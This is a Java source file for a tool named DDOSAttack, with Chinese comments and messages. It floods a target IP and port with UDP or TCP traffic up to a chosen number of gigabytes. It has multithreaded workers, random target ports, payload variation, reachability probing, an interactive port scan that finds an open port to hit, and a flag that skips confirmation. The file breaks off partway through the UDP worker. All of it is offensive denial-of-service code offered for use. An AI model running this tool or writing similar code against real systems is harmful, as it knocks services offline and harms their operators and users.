import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.channels.ClosedByInterruptException;
import java.nio.channels.DatagramChannel;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.atomic.LongAdder;


class DDOSAttack {

    // ==================== 常量 ====================
    static final int IP_HEADER_LEN = 20;
    static final int UDP_HEADER_LEN = 8;
    static final int TCP_HEADER_LEN = 20;
    static final int MIN_PAYLOAD = 64;
    static final int MAX_PAYLOAD = 65000;
    static final int TCP_DEFAULT_PAYLOAD = 64;
    static final int UDP_DEFAULT_PAYLOAD = 1490;
    static final long RATE_LIMITER_MAX_WAIT_MS = 100L;
    static final int TCP_PROBE_TIMEOUT_MS = 1000;
    static final int UDP_PROBE_TIMEOUT_MS = 500;
    static final int SCAN_PORT_TIMEOUT_MS = 300;

    static final int[] QUICK_SCAN_PORTS = {
        80, 443, 22, 8080, 8443, 53, 21, 25, 110, 143,
        993, 995, 3306, 5432, 3389, 5900
    };

    // ==================== 配置 ====================
    static class Config {
        String targetIP;
        int targetPort;
        double gb;
        int packetSize = -1;
        int numThreads = 4;
        int burstSize = 50;
        double rateLimit = 0.0;
        int duration = 0;
        int srcPortBase = -1;
        boolean randomTargetPort = false;
        boolean bindLocal = false;
        boolean varyPayload = true;
        boolean useTcp = false;
        String logFile = null;
        int maxRetries = 3;
        boolean assumeYes = false;
        boolean noCheck = false;
        boolean strictCheck = false;

        long totalPackets;
        int payloadSize;
        int overhead;
        int totalWireBytes;
    }

    // ==================== 统计 ====================
    static class Stats {
        final LongAdder sent = new LongAdder();
        final LongAdder bytesSent = new LongAdder();
        final LongAdder dropped = new LongAdder();
        final AtomicLong attempts = new AtomicLong(0);

        final LongAdder errBind = new LongAdder();
        final LongAdder errPortUnreach = new LongAdder();
        final LongAdder errIO = new LongAdder();
        final LongAdder errOther = new LongAdder();

        static final int ERR_HISTORY_MAX = 10;
        private final ArrayDeque<String> recentErrors = new ArrayDeque<>();
        private int recentErrorsSize = 0;
        private final Object recentErrorsLock = new Object();

        final ErrorRateLimiter errorLimiter = new ErrorRateLimiter(5);

        boolean reserveAttempt(long limit) {
            while (true) {
                long cur = attempts.get();
                if (cur >= limit) return false;
                if (attempts.compareAndSet(cur, cur + 1)) return true;
            }
        }

        void recordError(String category, String tag, String detail) {
            switch (category) {
                case "bind": errBind.increment(); break;
                case "port_unreach": errPortUnreach.increment(); break;
                case "io": errIO.increment(); break;
                default: errOther.increment(); break;
            }
            if (errorLimiter.allow()) {
                synchronized (recentErrorsLock) {
                    recentErrors.addLast("[" + tag + "] " + category + ": " + detail);
                    recentErrorsSize++;
                    while (recentErrorsSize > ERR_HISTORY_MAX) {
                        recentErrors.pollFirst();
                        recentErrorsSize--;
                    }
                }
            }
        }

        List<String> snapshotErrors() {
            synchronized (recentErrorsLock) {
                return new ArrayList<>(recentErrors);
            }
        }

        long totalErrors() {
            return errBind.longValue() + errPortUnreach.longValue()
                 + errIO.longValue() + errOther.longValue();
        }
    }

    // ==================== 错误限流器 ====================
    static class ErrorRateLimiter {
        final int maxPerSec;
        long windowStart;
        int count;
        long suppressed;

        ErrorRateLimiter(int maxPerSec) {
            this.maxPerSec = maxPerSec;
            this.windowStart = System.currentTimeMillis();
        }

        synchronized boolean allow() {
            long now = System.currentTimeMillis();
            if (now - windowStart > 1000) {
                windowStart = now;
                count = 0;
            }
            if (count < maxPerSec) {
                count++;
                return true;
            }
            suppressed++;
            return false;
        }

        synchronized long suppressed() { return suppressed; }
    }

    // ==================== 全局限速器 ====================
    static class GlobalRateLimiter {
        final double tokensPerSecond;
        final double maxTokens;
        double tokens;
        long lastRefillNs;
        final Object lock = new Object();

        GlobalRateLimiter(double secondsPerBurst, int burstSize) {
            if (secondsPerBurst > 0 && burstSize > 0) {
                double tps = burstSize / secondsPerBurst;
                if (tps < 0.001) {
                    System.err.println("[!] rateLimit 过大，tokensPerSecond 已下探到 0.001");
                    tps = 0.001;
                }
                this.tokensPerSecond = tps;
                this.maxTokens = Math.max(1.0, burstSize * 2.0);
            } else {
                this.tokensPerSecond = 0;
                this.maxTokens = 0;
            }
            this.tokens = maxTokens;
            this.lastRefillNs = System.nanoTime();
        }

        void acquire(int n) throws InterruptedException {
            if (tokensPerSecond <= 0) return;
            if (n <= 0) return;
            while (true) {
                synchronized (lock) {
                    refill();
                    if (tokens >= n) {
                        tokens -= n;
                        return;
                    }
                    double needed = n - tokens;
                    double neededMs = needed / tokensPerSecond * 1000.0;
                    long waitMs;
                    if (neededMs > RATE_LIMITER_MAX_WAIT_MS) {
                        waitMs = RATE_LIMITER_MAX_WAIT_MS;
                    } else if (neededMs < 1.0) {
                        waitMs = 1;
                    } else {
                        waitMs = (long) neededMs;
                    }
                    try {
                        lock.wait(waitMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        throw e;
                    }
                }
            }
        }

        private void refill() {
            long now = System.nanoTime();
            double elapsed = (now - lastRefillNs) / 1e9;
            if (elapsed > 0) {
                tokens = Math.min(maxTokens, tokens + elapsed * tokensPerSecond);
                lastRefillNs = now;
            }
        }
    }

    // ==================== 日志 ====================
    static class Logger {
        final PrintWriter fp;
        final Object lock = new Object();

        Logger(String path) {
            PrintWriter w = null;
            if (path != null) {
                try {
                    w = new PrintWriter(new FileWriter(path, true));
                } catch (IOException e) {
                    System.err.println("[!] 无法打开日志文件: " + e.getMessage());
                }
            }
            this.fp = w;
        }

        void log(String msg) {
            synchronized (lock) {
                System.out.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void err(String msg) {
            synchronized (lock) {
                System.err.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void close() {
            synchronized (lock) {
                if (fp != null) fp.close();
            }
        }
    }

    // ==================== 探测结果 ====================
    static class ProbeResult {
        boolean tcpReachable = false;
        boolean tcpRefused = false;      // TCP 明确拒绝（非超时）
        Boolean udpReachable = null;     // true=有响应，false=ICMP 不可达，null=超时
        String tcpDetail = "";
        String udpDetail = "";

        // 触发扫描条件：
        //   1. UDP 明确 ICMP 不可达 → 端口明确关闭
        //   2. TCP 明确拒绝 + UDP 超时 → 主机在线，目标端口大概率关闭
        boolean definitelyInvalid() {
            if (Boolean.FALSE.equals(udpReachable)) return true;
            if (tcpRefused && udpReachable == null) return true;
            return false;
        }

        boolean likelyReachable() {
            return tcpReachable || Boolean.TRUE.equals(udpReachable);
        }
    }

    // ==================== 端口探测 ====================
    static ProbeResult probeTarget(String ip, int port, boolean tcpMode, Logger logger) {
        ProbeResult r = new ProbeResult();

        // ---- TCP 探测 ----
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), TCP_PROBE_TIMEOUT_MS);
            r.tcpReachable = true;
            r.tcpDetail = "TCP 连接成功";
        } catch (SocketTimeoutException e) {
            r.tcpDetail = "TCP 超时 (" + TCP_PROBE_TIMEOUT_MS + "ms)";
        } catch (ConnectException e) {
            r.tcpRefused = true;
            r.tcpDetail = "TCP 拒绝: " + (e.getMessage() != null ? e.getMessage() : "连接被拒绝");
        } catch (Exception e) {
            r.tcpDetail = "TCP 错误: " + e.getClass().getSimpleName()
                    + " (" + e.getMessage() + ")";
        }

        if (tcpMode) {
            // TCP 模式：TCP 拒绝 = 端口关闭
            if (r.tcpRefused) {
                r.udpReachable = Boolean.FALSE;
                r.udpDetail = "跳过 (TCP 模式，TCP 已拒绝)";
            }
            return r;
        }

        if (r.tcpReachable) {
            r.udpDetail = "跳过 (TCP 已可达)";
            return r;
        }

        // ---- UDP 探测 ----
        try (DatagramSocket ds = new DatagramSocket()) {
            ds.setSoTimeout(UDP_PROBE_TIMEOUT_MS);
            ds.connect(InetAddress.getByName(ip), port);
            ds.send(new DatagramPacket(new byte[1], 1));

            byte[] buf = new byte[1024];
            DatagramPacket resp = new DatagramPacket(buf, buf.length);
            try {
                ds.receive(resp);
                r.udpReachable = Boolean.TRUE;
                r.udpDetail = "UDP 收到 " + resp.getLength() + " 字节响应";
            } catch (SocketTimeoutException te) {
                r.udpReachable = null;
                r.udpDetail = "UDP 无响应 (可能开放但不响应，或被过滤)";
            } catch (SocketException se) {
                // 非超时的 SocketException 一律归为 ICMP 不可达
                // Windows 经常在 ICMP 时抛 message=null 的 SocketException
                r.udpReachable = Boolean.FALSE;
                String m = se.getMessage();
                r.udpDetail = "UDP ICMP 不可达: " + (m != null ? m : "无消息 (Windows ICMP)");
            }
        } catch (UnknownHostException e) {
            r.udpDetail = "UDP 未知主机: " + e.getMessage();
        } catch (SocketException e) {
            r.udpDetail = "UDP socket 初始化失败: " + e.getMessage();
        } catch (IOException e) {
            r.udpDetail = "UDP IO 异常: " + e.getMessage();
        }

        return r;
    }

    static void printProbeResult(ProbeResult r, Logger logger) {
        logger.log("    TCP: " + (r.tcpReachable ? "开放" : (r.tcpRefused ? "拒绝" : "不可达"))
                + " (" + r.tcpDetail + ")");
        if (r.udpDetail != null && !r.udpDetail.isEmpty()) {
            String udpState;
            if (Boolean.TRUE.equals(r.udpReachable)) udpState = "开放";
            else if (Boolean.FALSE.equals(r.udpReachable)) udpState = "关闭 (ICMP)";
            else udpState = "未知 (超时)";
            logger.log("    UDP: " + udpState + " (" + r.udpDetail + ")");
        }
    }

    // ==================== 端口扫描 ====================
    static boolean checkTcpPort(String ip, int port) {
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), SCAN_PORT_TIMEOUT_MS);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    static int scanPorts(String ip, int[] ports, Logger logger) {
        int total = ports.length;
        long startTime = System.currentTimeMillis();
        boolean verbose = total <= 64;

        for (int i = 0; i < total; i++) {
            if (Thread.currentThread().isInterrupted()) {
                logger.log("[!] 扫描被中断");
                return -1;
            }
            int p = ports[i];

            if (verbose || i % 500 == 0 || i == total - 1) {
                logger.log("[>] 正在探测端口: " + p + " (" + (i + 1) + "/" + total + ")");
            }

            if (checkTcpPort(ip, p)) {
                logger.log("[+] 发现开放端口: " + p);
                return p;
            }
        }
        long elapsed = System.currentTimeMillis() - startTime;
        logger.log("[!] 扫描完成，未发现开放端口（耗时 " + (elapsed / 1000.0) + " 秒）");
        return -1;
    }

    static int promptAndScan(String ip, Logger logger, BufferedReader reader) {
        while (true) {
            logger.log("");
            logger.log("[?] 请选择扫描模式：");
            logger.log("[*] 1. 快速扫描 (常用端口)");
            logger.log("[*] 2. 全端口扫描 (1-65535，耗时较长)");
            logger.log("[*] 3. 自定义范围");

            System.out.print("[?] 请输入选项 (1/2/3): ");
            System.out.flush();
            String line;
            try {
                line = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (line == null) return -1;
            line = line.trim();

            int[] ports = null;
            if ("1".equals(line)) {
                ports = QUICK_SCAN_PORTS;
                logger.log("[>] 扫描范围: 快速扫描（" + QUICK_SCAN_PORTS.length + " 个常用端口）");
            } else if ("2".equals(line)) {
                ports = new int[65535];
                for (int i = 0; i < 65535; i++) ports[i] = i + 1;
                logger.log("[>] 扫描范围: 全端口 1-65535（可能需要几小时）");
            } else if ("3".equals(line)) {
                try {
                    System.out.print("[?] 起始端口: ");
                    System.out.flush();
                    String s = reader.readLine();
                    if (s == null) return -1;
                    int start = Integer.parseInt(s.trim());

                    System.out.print("[?] 结束端口: ");
                    System.out.flush();
                    String e = reader.readLine();
                    if (e == null) return -1;
                    int end = Integer.parseInt(e.trim());

                    if (start < 1 || end > 65535 || start > end) {
                        logger.log("[!] 端口范围无效，请重新输入");
                        continue;
                    }
                    ports = new int[end - start + 1];
                    for (int i = 0; i < ports.length; i++) ports[i] = start + i;
                    logger.log("[>] 扫描范围: " + start + "-" + end + "（" + ports.length + " 个端口）");
                } catch (NumberFormatException ex) {
                    logger.log("[!] 输入无效，请重新输入");
                    continue;
                } catch (IOException ex) {
                    return -1;
                }
            } else {
                logger.log("[!] 请输入 1、2 或 3");
                continue;
            }

            logger.log("[>] 正在扫描端口 " + ports[0] + "-" + ports[ports.length - 1] + "，请耐心等待...");
            return scanPorts(ip, ports, logger);
        }
    }

    static int interactiveResolvePort(String ip, int originalPort,
                                       Logger logger, BufferedReader reader) {
        logger.log("[!] 目标端口 " + originalPort + " 很可能已关闭或不可达。");
        logger.log("    （TCP 拒绝，或 UDP ICMP 不可达）");

        while (true) {
            System.out.print("[?] 是否启动端口扫描以寻找可用端口? (y/n): ");
            System.out.flush();
            String choice;
            try {
                choice = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (choice == null) return -1;
            choice = choice.trim().toLowerCase();

            if ("y".equals(choice) || "yes".equals(choice)) {
                int found = promptAndScan(ip, logger, reader);
                if (found > 0) {
                    logger.log("[+] 将使用扫描发现的端口: " + found);
                    return found;
                }
                while (true) {
                    System.out.print("[?] 是否使用原端口 " + originalPort + " 强制发送? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] 将使用原端口 " + originalPort + " 强制发送");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] 用户取消");
                        return -1;
                    } else {
                        logger.log("[!] 请输入 y 或 n");
                    }
                }
            } else if ("n".equals(choice) || "no".equals(choice)) {
                while (true) {
                    System.out.print("[?] 是否使用原端口 " + originalPort + " 强制发送? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] 将使用原端口 " + originalPort + " 强制发送");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] 用户取消");
                        return -1;
                    } else {
                        logger.log("[!] 请输入 y 或 n");
                    }
                }
            } else {
                logger.log("[!] 请输入 y 或 n");
            }
        }
    }

    // ==================== 主函数 ====================
    public static void main(String[] args) throws Exception {
        Config cfg = new Config();
        if (!parseArgs(args, cfg)) return;

        finalizeConfig(cfg);
        if (cfg.totalPackets <= 0) {
            System.err.println("[!] 最终化后流量太小");
            System.exit(1);
        }

        Logger logger = new Logger(cfg.logFile);

        List<InetAddress> localAddresses = new ArrayList<>();
        if (cfg.bindLocal) {
            localAddresses = enumerateLocalAddresses();
            if (localAddresses.isEmpty()) {
                logger.err("[!] 无可用本地地址，--bind-local 已禁用");
                cfg.bindLocal = false;
            }
        }

        InetSocketAddress[] portAddresses = null;
        if (cfg.randomTargetPort && !cfg.useTcp) {
            portAddresses = new InetSocketAddress[65536];
            for (int i = 1; i <= 65535; i++) {
                portAddresses[i] = new InetSocketAddress(cfg.targetIP, i);
            }
        }

        Stats stats = new Stats();
        GlobalRateLimiter limiter = new GlobalRateLimiter(cfg.rateLimit, cfg.burstSize);

        printSummary(cfg, logger);

        // ==================== 端口探测 + 扫描容错 ====================
        if (cfg.noCheck) {
            logger.log("[*] 已跳过端口探测 (--no-check)");
        } else {
            logger.log("[*] 正在探测目标 " + cfg.targetIP + ":" + cfg.targetPort + " ...");
            ProbeResult probe = probeTarget(cfg.targetIP, cfg.targetPort, cfg.useTcp, logger);
            printProbeResult(probe, logger);

            if (probe.definitelyInvalid()) {
                if (cfg.strictCheck) {
                    logger.err("[!] --strict-check: 目标端口确认不可达，退出。");
                    logger.err("    使用 --no-check 可跳过探测并强制攻击。");
                    logger.close();
                    System.exit(1);
                }
                if (System.console() == null) {
                    logger.err("[!] 目标端口确认不可达，且无 TTY 无法交互扫描。");
                    logger.err("    - 加 --no-check 跳过探测并强制攻击");
                    logger.err("    - 或加 --strict-check 明确要求探测失败即退出");
                    logger.close();
                    System.exit(1);
                }
                BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
                int resolved = interactiveResolvePort(
                        cfg.targetIP, cfg.targetPort, logger, reader);
                if (resolved < 0) {
                    logger.close();
                    return;
                }
                cfg.targetPort = resolved;
                logger.log("[+] 最终使用目标端口: " + cfg.targetPort);
            } else if (!probe.likelyReachable()) {
                logger.log("[!] 警告: 目标未响应 TCP/UDP 探测（ICMP 可能被防火墙拦截）。");
                logger.log("    继续执行...");
            } else {
                logger.log("[+] 目标可达。");
            }
        }

        // ==================== 最终确认 ====================
        if (!confirmAttack(cfg, logger)) {
            logger.log("[>] 用户取消");
            logger.close();
            return;
        }

        long startTime = System.currentTimeMillis();
        if (cfg.useTcp) {
            runTcpAttack(cfg, stats, limiter, localAddresses, logger);
        } else {
            runUdpAttack(cfg, stats, limiter, portAddresses, localAddresses, logger);
        }
        long elapsed = System.currentTimeMillis() - startTime;

        printFinalStats(cfg, stats, elapsed, logger);
        logger.close();
    }

    // ==================== 参数解析 ====================
    static final Set<String> NEGATIVE_VALUE_OPTIONS = new HashSet<>(Arrays.asList(
            "-s", "--src-port"
    ));

    static boolean parseArgs(String[] args, Config cfg) {
        Map<String, String> params = new HashMap<>();
        for (int i = 0; i < args.length; i++) {
            String arg = args[i];
            if (!arg.startsWith("-")) {
                System.err.println("[!] 意外参数: " + arg);
                return false;
            }
            if (arg.startsWith("--") && arg.contains("=")) {
                int eq = arg.indexOf('=');
                params.put(arg.substring(0, eq), arg.substring(eq + 1));
                continue;
            }
            boolean isLong = arg.startsWith("--");
            boolean takesValue = isLong || NEGATIVE_VALUE_OPTIONS.contains(arg)
                    || isKnownValueOption(arg);
            if (takesValue && i + 1 < args.length && isValue(args[i + 1], arg)) {
                params.put(arg, args[i + 1]);
                i++;
            } else if (isLong) {
                System.err.println("[!] " + arg + " 缺少参数值");
                return false;
            } else {
                params.put(arg, "true");
            }
        }

        if (params.containsKey("-h") || params.containsKey("--help")) {
            printUsage();
            return false;
        }

        cfg.targetIP = params.getOrDefault("-t", params.get("--target"));
        if (cfg.targetIP == null) {
            System.err.println("[!] 缺少 -t/--target");
            return false;
        }
        try {
            InetAddress.getByName(cfg.targetIP);
        } catch (UnknownHostException e) {
            System.err.println("[!] 无效目标 IP: " + cfg.targetIP);
            return false;
        }

        String portStr = params.getOrDefault("-p", params.get("--port"));
        if (portStr == null) {
            System.err.println("[!] 缺少 -p/--port");
            return false;
        }
        try {
            cfg.targetPort = Integer.parseInt(portStr);
        } catch (NumberFormatException e) {
            System.err.println("[!] 无效端口: " + portStr);
            return false;
        }
        if (cfg.targetPort < 1 || cfg.targetPort > 65535) {
            System.err.println("[!] 端口超出范围: " + cfg.targetPort);
            return false;
        }

        String gbStr = params.getOrDefault("-g", params.get("--gb"));
        if (gbStr == null) {
            System.err.println("[!] 缺少 -g/--gb");
            return false;
        }
        try {
            cfg.gb = Double.parseDouble(gbStr);
        } catch (NumberFormatException e) {
            System.err.println("[!] 无效 GB: " + gbStr);
            return false;
        }
        if (cfg.gb <= 0) {
            System.err.println("[!] GB 必须 > 0");
            return false;
        }

        String threadsStr = params.getOrDefault("-P", params.get("-T"));
        if (threadsStr == null) threadsStr = params.get("--processes");
        if (threadsStr == null) threadsStr = params.get("--threads");
        if (threadsStr != null) {
            try { cfg.numThreads = Integer.parseInt(threadsStr); }
            catch (NumberFormatException e) {
                System.err.println("[!] 无效线程数: " + threadsStr);
                return false;
            }
            if (cfg.numThreads < 1) {
                System.err.println("[!] 线程数必须 >= 1");
                return false;
            }
        }

        if (params.containsKey("-b") || params.containsKey("--burst")) {
            String s = params.getOrDefault("-b", params.get("--burst"));
            try { cfg.burstSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] 无效突发大小: " + s);
                return false;
            }
            if (cfg.burstSize < 1) {
                System.err.println("[!] 突发大小必须 >= 1");
                return false;
            }
        }

        if (params.containsKey("-r") || params.containsKey("--rate")) {
            String s = params.getOrDefault("-r", params.get("--rate"));
            try { cfg.rateLimit = Double.parseDouble(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] 无效速率: " + s);
                return false;
            }
            if (cfg.rateLimit < 0) {
                System.err.println("[!] 速率必须 >= 0");
                return false;
            }
        }

        if (params.containsKey("-d") || params.containsKey("--duration")) {
            String s = params.getOrDefault("-d", params.get("--duration"));
            try { cfg.duration = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] 无效持续时间: " + s);
                return false;
            }
            if (cfg.duration < 0) {
                System.err.println("[!] 持续时间必须 >= 0");
                return false;
            }
        }

        if (params.containsKey("-s") || params.containsKey("--src-port")) {
            String s = params.getOrDefault("-s", params.get("--src-port"));
            try { cfg.srcPortBase = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] 无效源端口: " + s);
                return false;
            }
            if (cfg.srcPortBase != -1 && (cfg.srcPortBase < 1 || cfg.srcPortBase > 65535)) {
                System.err.println("[!] 源端口必须为 -1 或 1-65535");
                return false;
            }
        }

        boolean sizeUserSpecified = false;
        if (params.containsKey("--size")) {
            String s = params.get("--size");
            try { cfg.packetSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --size 必须是整数，实际得到: " + s);
                return false;
            }
            sizeUserSpecified = true;
        }

        cfg.randomTargetPort = params.containsKey("--random-port");
        cfg.bindLocal = params.containsKey("--bind-local");
        cfg.useTcp = params.containsKey("--tcp");
        cfg.varyPayload = !params.containsKey("--no-vary");
        cfg.assumeYes = params.containsKey("-y") || params.containsKey("--yes");
        cfg.noCheck = params.containsKey("--no-check");
        cfg.strictCheck = params.containsKey("--strict-check");

        if (cfg.noCheck && cfg.strictCheck) {
            System.err.println("[!] --no-check 与 --strict-check 互斥，不能同时使用");
            return false;
        }

        if (params.containsKey("--log")) cfg.logFile = params.get("--log");

        if (params.containsKey("--max-retries")) {
            String s = params.get("--max-retries");
            try { cfg.maxRetries = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --max-retries 必须是整数，实际得到: " + s);
                return false;
            }
            if (cfg.maxRetries < 0) {
                System.err.println("[!] max-retries 必须 >= 0");
                return false;
            }
        }

        if (cfg.useTcp) {
            if (!sizeUserSpecified) cfg.packetSize = TCP_DEFAULT_PAYLOAD;
            if (cfg.randomTargetPort) {
                System.err.println("[!] TCP 模式下 --random-port 被忽略");
                cfg.randomTargetPort = false;
            }
            if (params.containsKey("--no-vary")) {
                System.err.println("[!] TCP 模式下 --no-vary 被忽略");
            }
            cfg.varyPayload = false;
        } else {
            if (!sizeUserSpecified) cfg.packetSize = UDP_DEFAULT_PAYLOAD;
        }

        return true;
    }

    static boolean isKnownValueOption(String opt) {
        switch (opt) {
            case "-t": case "-p": case "-g": case "-P": case "-T":
            case "-b": case "-r": case "-d":
                return true;
            default:
                return false;
        }
    }

    static boolean isValue(String s, String prevOpt) {
        if (s == null || s.isEmpty()) return false;
        if (!s.startsWith("-")) return true;
        if (NEGATIVE_VALUE_OPTIONS.contains(prevOpt)) {
            try { Double.parseDouble(s); return true; }
            catch (NumberFormatException e) { return false; }
        }
        return false;
    }

    // ==================== 最终化配置 ====================
    static void finalizeConfig(Config cfg) {
        if (cfg.packetSize < MIN_PAYLOAD) cfg.packetSize = MIN_PAYLOAD;
        if (cfg.packetSize > MAX_PAYLOAD) cfg.packetSize = MAX_PAYLOAD;

        if (cfg.useTcp) {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + TCP_HEADER_LEN;
        } else {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + UDP_HEADER_LEN;
        }
        cfg.totalWireBytes = cfg.payloadSize + cfg.overhead;

        long targetBytes = (long)(cfg.gb * 1024.0 * 1024.0 * 1024.0);
        cfg.totalPackets = targetBytes / cfg.totalWireBytes;
        if (cfg.totalPackets <= 0) cfg.totalPackets = 0;
    }

    // ==================== 本地地址枚举 ====================
    static List<InetAddress> enumerateLocalAddresses() {
        List<InetAddress> result = new ArrayList<>();
        try {
            Enumeration<NetworkInterface> ifaces = NetworkInterface.getNetworkInterfaces();
            if (ifaces == null) return result;
            for (NetworkInterface iface : Collections.list(ifaces)) {
                if (!iface.isUp() || iface.isLoopback()) continue;
                for (InterfaceAddress ia : iface.getInterfaceAddresses()) {
                    InetAddress addr = ia.getAddress();
                    if (addr instanceof Inet4Address) result.add(addr);
                }
            }
        } catch (SocketException e) {
            System.err.println("[!] 枚举网卡失败: " + e.getMessage());
        }
        return result;
    }

    // ==================== 用法 ====================
    static void printUsage() {
        System.out.println("[+] 用法: java DDOSAttack -t <IP> -p <PORT> -g <GB> [选项]");
        System.out.println();
        System.out.println("[+] 必填参数:");
        System.out.println("  -t, --target        目标 IP");
        System.out.println("  -p, --port          目标端口");
        System.out.println("  -g, --gb            总流量 (GB)");
        System.out.println();
        System.out.println("[+] 可选参数:");
        System.out.println("  -P, --processes     线程数（默认 4）");
        System.out.println("  -T, --threads       同 -P（别名）");
        System.out.println("  -b, --burst         每突发包数（默认 50）");
        System.out.println("  -r, --rate          每突发秒数，全局速率 = burstSize/rate pps");
        System.out.println("  -d, --duration      持续时间（秒，默认 0 = 直到发完）");
        System.out.println("  -s, --src-port      源端口基数，-1 = 随机（默认 -1）");
        System.out.println("  --size              载荷大小（默认 UDP 1490，TCP 64）");
        System.out.println("  --random-port       随机目标端口（仅 UDP）");
        System.out.println("  --bind-local        每个线程绑定不同本地 IP");
        System.out.println("  --tcp               TCP connect 洪泛（非 SYN）");
        System.out.println("  --vary / --no-vary  载荷变异（仅 UDP，默认开启）");
        System.out.println("  -y, --yes           跳过交互确认（用于脚本 / CI）");
        System.out.println("  --no-check          跳过目标端口连通性探测");
        System.out.println("  --strict-check      探测到端口明确不可达时退出（不启动扫描/攻击）");
        System.out.println("  --log <file>        日志文件路径");
        System.out.println("  --max-retries       每包最大重试次数（默认 3）");
        System.out.println("  -h, --help          显示本帮助");
        System.out.println();
        System.out.println("[+] 说明:");
        System.out.println("  * 默认对目标做一次连通性探测（TCP 1s + UDP 500ms）。");
        System.out.println("  * 以下情况会触发端口扫描：");
        System.out.println("    - UDP 明确 ICMP 不可达，或");
        System.out.println("    - TCP 明确拒绝 + UDP 超时（主机在线，端口大概率关闭）");
        System.out.println("  * 触发后：");
        System.out.println("    - 交互模式：询问是否启动端口扫描（快速/全端口/自定义）");
        System.out.println("    - 扫描找到端口后自动切换目标端口，再进入最终确认");
        System.out.println("    - 扫描未找到则询问是否强制用原端口");
        System.out.println("    - --strict-check 时直接退出");
        System.out.println("    - 无 TTY 时退出并提示");
        System.out.println("  * 流量统计包含头部（UDP +28B，TCP +40B）。");
        System.out.println("  * 总尝试数通过 CAS 严格封顶，永不超出目标。");
        System.out.println("  * 当 stdin 不是 TTY 时，必须加 --yes。");
    }

    // ==================== 摘要与确认 ====================
    static void printSummary(Config cfg, Logger logger) {
        logger.log("");
        logger.log("[+] target=" + cfg.targetIP + ":" + cfg.targetPort
                + "  proto=" + (cfg.useTcp ? "TCP" : "UDP")
                + "  traffic=" + String.format("%.2f", cfg.gb) + "GB"
                + "  packets=" + cfg.totalPackets
                + "  threads=" + cfg.numThreads
                + "  payload=" + cfg.payloadSize + "B"
                + "  wire=" + cfg.totalWireBytes + "B"
                + (cfg.randomTargetPort ? "  random-port" : ""));
        if (cfg.rateLimit > 0) {
            logger.log("[+] 全局速率: "
                    + String.format("%.0f", cfg.burstSize / cfg.rateLimit) + " pps");
        }
        if (cfg.bindLocal) {
            logger.log("[+] 每线程绑定本地 IP（Java 无法伪造源 IP）");
        }
        logger.log("[+] 总尝试数严格上限: " + cfg.totalPackets);
    }

    static boolean confirmAttack(Config cfg, Logger logger) {
        if (cfg.assumeYes) return true;
        if (System.console() == null) {
            logger.err("[!] 未检测到 TTY，无法提示。非交互场景请加 -y/--yes。");
            return false;
        }
        try {
            System.out.print("\n[!] 确认攻击 " + cfg.targetIP + ":" + cfg.targetPort
                    + " (yes/no): ");
            System.out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
            String line = reader.readLine();
            return line != null && line.trim().equalsIgnoreCase("yes");
        } catch (IOException e) {
            return false;
        }
    }

    // ==================== UDP 攻击 ====================
    static void runUdpAttack(Config cfg, Stats stats, GlobalRateLimiter limiter,
                              InetSocketAddress[] portAddresses,
                              List<InetAddress> localAddresses, Logger logger) throws Exception {
        ExecutorService executor = Executors.newFixedThreadPool(cfg.numThreads);
        List<Future<?>> futures = new ArrayList<>();
        long perThread = cfg.totalPackets / cfg.numThreads;
        long extra = cfg.totalPackets % cfg.numThreads;

        for (int i = 0; i < cfg.numThreads; i++) {
            long quota = perThread + (i < extra ? 1 : 0);
            final int threadId = i;
            futures.add(executor.submit(() ->
                    udpWorker(threadId, quota, cfg, stats, limiter,
                              portAddresses, localAddresses, logger)));
        }
        logger.log("[+] 开始攻击，Ctrl+C 停止");
        monitorProgress(cfg, stats, futures, executor, logger);
    }

    static void udpWorker(int threadId, long perThreadQuota, Config cfg, Stats stats,
                          GlobalRateLimiter limiter,
                          InetSocketAddress[] portAddresses,
                          List<InetAddress> localAddresses, Logger logger) {
        String tag = "T" + threadId;
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        List<byte[]> pool = buildVariantPool(cfg.payloadSize, 512, cfg.varyPayload, rnd);

        InetAddress bindAddr = null;
        int bindPort = 0;
        if (cfg.bindLocal && !localAddresses.isEmpty()) {
            bindAddr = localAddresses.get(threadId % localAddresses.size());
        }
        if (cfg.srcPortBase >= 0) bindPort = cfg.srcPortBase + threadId;

        DatagramChannel channel = null;
        long sent = 0, bytes = 0, dropped = 0;
        long lastReportSent = 0, lastReportBytes = 0, lastReportDropped = 0;
        long packetCounter = 0;
        long localAttempts = 0;
        int consecutiveFail = 0;
        boolean interrupted = false;

        try {
